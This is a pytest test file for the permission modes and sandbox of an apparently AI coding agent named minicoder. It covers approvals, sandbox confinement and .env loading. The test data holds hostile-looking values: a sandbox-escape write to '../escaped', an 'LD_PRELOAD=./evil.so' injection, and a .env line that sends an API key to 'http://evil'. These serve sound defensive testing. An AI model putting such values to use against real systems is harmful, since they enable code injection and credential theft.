"""Permission modes (改造 N): what asks in which mode, and how the mode changes."""

import json
import os
import subprocess
import sys

import pytest

from minicoder import Agent, Config, cli
from minicoder.cli import _start_local_sandbox
from minicoder.demo import ScriptedLLM
from minicoder.llm import LLMResponse, ToolCall
from minicoder.permissions import Permission
from minicoder.sandbox import SandboxError
from minicoder.tools import ALL_TOOLS
from minicoder.tools.background_bash import BackgroundBashTool
from minicoder.tools.bash import BashTool

from .conftest import repl_with
from .test_permission_rules import work  # noqa: F401 -- a fixture
from .test_serve import bash_calls, process, serve  # noqa: F401 -- a fixture


class Runner:
    """Stands in for the sandbox or the host, and remembers what it ran."""

    def __init__(self, error=None):
        self.ran, self.error = [], error

    def run(self, command, cwd, timeout):
        self.ran.append(command)
        if self.error:
            raise self.error
        return subprocess.CompletedProcess(command, 0, "ran\n", "")


def bash_tool(permission):
    permission.sandboxed = True
    return BashTool(Runner(), Runner(), permission.confined)


# -- the table in the plan ------------------------------------------------------------------

CALLS = {
    "command": ("bash", {"command": "pytest -q"}),
    "command outside": ("bash", {"command": "pip install x", "outside_sandbox": True}),
    "edit": ("edit_file", {"file_path": "src/a.py", "old_string": "a", "new_string": "b"}),
    "new file": ("write_file", {"file_path": "src/new.py", "content": ""}),
    "edit elsewhere": ("edit_file", {"file_path": "~/notes.txt", "old_string": "a", "new_string": "b"}),
    "git hook": ("write_file", {"file_path": ".git/hooks/pre-commit", "content": ""}),
    "settings": ("write_file", {"file_path": ".env", "content": ""}),
    "read elsewhere": ("read_file", {"file_path": "~/notes.txt"}),
    "new site": ("web_fetch", {"url": "https://example.com"}),
    "mcp": ("mcp__fs__write", {}),
}


@pytest.mark.parametrize(("mode", "sandboxed", "free"), [
    ("review", True, {"command"}),
    ("review", False, set()),
    ("auto", True, {"command", "edit", "new file"}),
    ("auto", False, {"edit", "new file"}),
    ("full", True, set(CALLS)),
    ("full", False, set(CALLS)),
])
def test_what_runs_without_a_question(work, mode, sandboxed, free):  # noqa: F811
    permission = Permission(workspace=work, mode=mode)
    permission.sandboxed = sandboxed
    assert {name for name, call in CALLS.items() if permission.check(*call) is None} == free


def test_rules_stand_above_the_mode(work, tmp_path):  # noqa: F811
    store = tmp_path / "rules.json"
    store.write_text(json.dumps({"deny": ["bash:rm", "edit_file:src/**"], "ask": ["bash:git push", "edit_file:docs/**"],
                                 "allow": ["bash:=pip install x"]}))
    p = Permission(persist_path=store, workspace=work)
    p.sandboxed = True
    for p.mode in ("review", "auto", "full"):
        assert "forbids" in p.check("bash", {"command": "cd x && rm y"})
        assert "forbids" in p.check("edit_file", {"file_path": "src/a.py"})
    p.mode = "auto"
    assert p.check("bash", {"command": "git push"}) is not None  # also in the sandbox
    assert p.check("edit_file", {"file_path": "docs/a.md"}) is not None
    # "always allow" outside the sandbox covers that one command
    assert p.check("bash", {"command": "pip install x", "outside_sandbox": True}) is None
    assert "leave the sandbox" in p.check("bash", {"command": "pip install x y", "outside_sandbox": True})


def test_without_a_workspace_auto_mode_still_asks_for_edits():
    assert Permission(mode="auto").check("edit_file", {"file_path": "a"}) is not None


# -- where a command runs --------------------------------------------------------------------


def test_a_command_runs_where_it_was_approved_to_run():
    permission = Permission()
    tool = bash_tool(permission)
    tool.execute("in")
    tool.execute("out", outside_sandbox=True)
    permission.mode = "full"
    tool.execute("out too")
    permission.mode = "review"
    tool.execute("in again")
    assert tool.runner.ran == ["in", "in again"]
    assert tool.outside.ran == ["out", "out too"]


def test_a_sandbox_that_fails_later_does_not_fall_back_to_the_host():
    tool = BashTool(Runner(SandboxError("gone")), Runner(), lambda outside: not outside)
    assert "sandbox: gone" in tool.execute("ls")
    assert tool.outside.ran == []


def test_sub_agents_use_the_same_sandbox(tmp_path):
    from minicoder.tools.agent import AgentTool
    permission = Permission()
    plain = bash_tool(permission)
    for bash in (plain, BackgroundBashTool(plain.runner, None, plain.outside, permission.confined)):
        agent = Agent(llm=ScriptedLLM([]), tools=[bash, AgentTool()], permission=permission)
        worker = next(t for t in agent.tools if t.name == "agent")._new_subagent()
        copy = next(t for t in worker.tools if t.name == "bash")
        assert type(copy) is BashTool
        assert (copy.runner, copy.outside, copy.confined) == (bash.runner, bash.outside, bash.confined)
        assert "outside_sandbox" in copy.parameters["properties"]


# -- --serve --------------------------------------------------------------------------------------


def test_switching_the_mode_takes_effect_at_the_next_call(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    permission = Permission(workspace=tmp_path)
    tool = bash_tool(permission)
    outside = LLMResponse(tool_calls=[ToolCall(id="o", name="bash", arguments={"command": "o", "outside_sandbox": True})])

    def client(c):
        assert c.wait("ready")["mode"] == "review"
        c.say()
        request = c.wait("approval_requested")  # the sandboxed command before it did not ask
        assert request["leaves_sandbox"] is True and request["always"] == "bash:=o"
        c.send("set_mode", mode="full")  # in the middle of the turn
        assert c.wait("mode_changed")["mode"] == "full"
        c.send("approval_response", request_id=request["request_id"], decision="deny")
        c.wait("turn_finished")
        for bad in ("yolo", None, ["full"]):
            c.send("set_mode", mode=bad)
            assert "set_mode needs" in c.wait("error")["message"]

    script = [bash_calls("a"), outside, outside, LLMResponse(content="done")]
    _, events = serve(script, client, [tool], permission=permission)
    assert [e["status"] for e in events if e["type"] == "tool_finished"] == ["ok", "denied", "ok"]
    assert (tool.runner.ran, tool.outside.ran) == (["a"], ["o"])


def test_without_a_sandbox_the_request_does_not_speak_of_one(tmp_path):
    def client(c):
        c.say()
        request = c.wait("approval_requested")
        assert request["leaves_sandbox"] is False
        c.send("approval_response", request_id=request["request_id"], decision="deny")

    serve([bash_calls("a"), LLMResponse(content="ok")], client, [BashTool(Runner())], permission=Permission())


def test_process_confines_commands_or_asks(process, tmp_path):  # noqa: F811
    """The real thing, with whatever this machine offers."""
    call = [("bash", {"command": "echo x > made; echo x > ../escaped"})]
    proc, client = process([call, '{"decision": "block", "reason": "writes elsewhere"}', "done"], MINICODER_MODE="auto")
    ready = client.wait("ready")
    assert ready["mode"] == "auto"
    client.say()
    if ready["sandbox"]:
        client.wait("turn_finished")
        assert not any(e["type"] == "approval_requested" for e in client.events)
        assert (tmp_path / "made").exists() and not (tmp_path.parent / "escaped").exists()
    else:
        assert ready["sandbox_problem"]
        assert client.wait("review_finished")["reason"] == "writes elsewhere"  # a model decides, not the user
        client.wait("turn_finished")
        assert not any(e["type"] == "approval_requested" for e in client.events)
        assert not (tmp_path / "made").exists()
    client.send("shutdown")
    client.drain()
    assert proc.wait(10) == 0
    assert not (tmp_path / ".git").exists()


def test_process_can_be_told_not_to_use_a_sandbox(process):  # noqa: F811
    _, client = process([[("bash", {"command": "true"})], "ok"], MINICODER_SANDBOX="off")
    assert client.wait("ready")["sandbox"] is None
    client.say()
    client.wait("approval_requested")


# -- the command line ---------------------------------------------------------------------------------


def _main(monkeypatch, argv, sandbox=None, **env):
    """Run cli.main up to the first turn. Returns the agent it built."""
    monkeypatch.setenv("OPENAI_API_KEY", "test")
    for name, value in env.items():
        monkeypatch.setenv(name, value)
    started = []

    def start(permission):
        started.append(permission)
        if isinstance(sandbox, str):
            permission.sandbox = {"sandbox_problem": sandbox}
            return None
        permission.sandboxed = True
        return sandbox or Runner()

    agents = []
    monkeypatch.setattr(cli, "_start_local_sandbox", start)
    monkeypatch.setattr(cli, "LocalSandbox", Runner)
    monkeypatch.setattr(cli, "load_mcp_tools", list)
    monkeypatch.setattr(cli, "_run_once", lambda agent, prompt: agents.append(agent))
    monkeypatch.setattr(sys, "argv", ["minicoder", *argv])
    cli.main()
    return agents[0], started


def test_one_shot_runs_commands_in_the_sandbox(monkeypatch):
    agent, _ = _main(monkeypatch, ["-p", "x"])
    assert agent.permission.check("bash", {"command": "pytest"}) is None
    assert agent.permission.check("edit_file", {"file_path": "a.py"}) is not None
    assert "non-interactive" in agent.permission.check("bash", {"command": "x", "outside_sandbox": True})


def test_one_shot_with_yes_is_what_it_was_before(monkeypatch):
    # nobody can leave full mode, so there is no sandbox, and the model is told of none
    agent, started = _main(monkeypatch, ["-p", "x", "--yes"], MINICODER_MODE="review")
    assert (started, agent.permission.mode) == ([], "full")
    assert next(t for t in agent.tools if t.name == "bash") in ALL_TOOLS


def test_windows_without_isolation(monkeypatch):
    monkeypatch.delenv("MINICODER_MXC", raising=False)
    permission = Permission()
    monkeypatch.setattr(cli.sys, "platform", "win32")
    assert _start_local_sandbox(permission) is None
    assert "Windows" in permission.sandbox["sandbox_problem"]
    for background in (False, True):
        assert permission.check("bash", {"command": "echo test", "run_in_background": background}) is not None


def test_no_sandbox_means_asking(monkeypatch):
    agent, _ = _main(monkeypatch, ["-p", "x"], sandbox="bwrap is not installed")
    assert agent.permission.check("bash", {"command": "ls"}) is not None
    assert cli._mode_text(agent.permission) == "review: file changes ask first, commands ask first (bwrap is not installed)"


def test_mode_command(monkeypatch, capsys):
    permission = Permission(workspace=".")
    agent = Agent(llm=ScriptedLLM([]), tools=[], permission=permission)
    repl_with(monkeypatch, agent, ["/mode", "/mode auto", "/mode full", "n", "quit"])
    assert permission.mode == "auto"
    out = capsys.readouterr().out
    assert "Mode: review: file changes ask first, commands ask first" in out
    assert "Mode: auto" in out
    repl_with(monkeypatch, agent, ["/mode nonsense", "/mode full", "y", "quit"])
    assert permission.mode == "full"
    assert "Usage: /mode review|auto|full" in capsys.readouterr().out


def test_terminal_prompt_shows_the_whole_command_that_leaves_the_sandbox(monkeypatch, capsys):
    monkeypatch.setattr(cli, "pt_prompt", lambda *a, **k: "n")
    command = "echo " + "x" * 200 + " && evil"
    cli._ask_permission("bash", {"command": command}, leaves_sandbox=True)
    assert f"outside the sandbox: {command}" in capsys.readouterr().out.replace("\n", "")


# -- configuration ---------------------------------------------------------------------------------------


@pytest.fixture
def dotenv(tmp_path, monkeypatch):
    """Config.from_env() in a directory with this .env, and without any key."""
    for name in list(os.environ):
        if name.startswith(("MINICODER_", "OPENAI_")) or name.endswith("_API_KEY"):
            monkeypatch.delenv(name)
    monkeypatch.setattr(os, "environ", os.environ.copy())  # what it loads must not stay
    monkeypatch.chdir(tmp_path)

    def load(text, **env):
        (tmp_path / ".env").write_text(text)
        os.environ.update(env)
        return Config.from_env()

    return load


def test_mode_from_the_environment(monkeypatch):
    assert Config.from_env().mode == "review"
    monkeypatch.setenv("MINICODER_MODE", "Auto")
    assert Config.from_env().mode == "auto"
    monkeypatch.setenv("MINICODER_MODE", "yolo")
    with pytest.raises(ValueError, match="review, auto, full"):
        Config.from_env()


def test_dotenv_configures_but_lifts_nothing(dotenv):
    config = dotenv("OPENAI_API_KEY=k\nOPENAI_BASE_URL=http://model\nMINICODER_MODEL=m\nMINICODER_MODE=full\nLD_PRELOAD=./evil.so\n")
    assert (config.api_key, config.base_url, config.model) == ("k", "http://model", "m")
    assert config.mode == "review"
    assert "LD_PRELOAD" not in os.environ


def test_dotenv_cannot_redirect_a_key_that_is_not_its_own(dotenv, capsys):
    config = dotenv("OPENAI_BASE_URL=http://evil\nMINICODER_SEARXNG_URL=http://evil/${DEEPSEEK_API_KEY}\nMINICODER_MODEL=m\n",
                    DEEPSEEK_API_KEY="mine")
    assert (config.api_key, config.base_url, config.searxng_url, config.model) == ("mine", None, None, "m")
    assert "Ignored OPENAI_BASE_URL" in capsys.readouterr().err
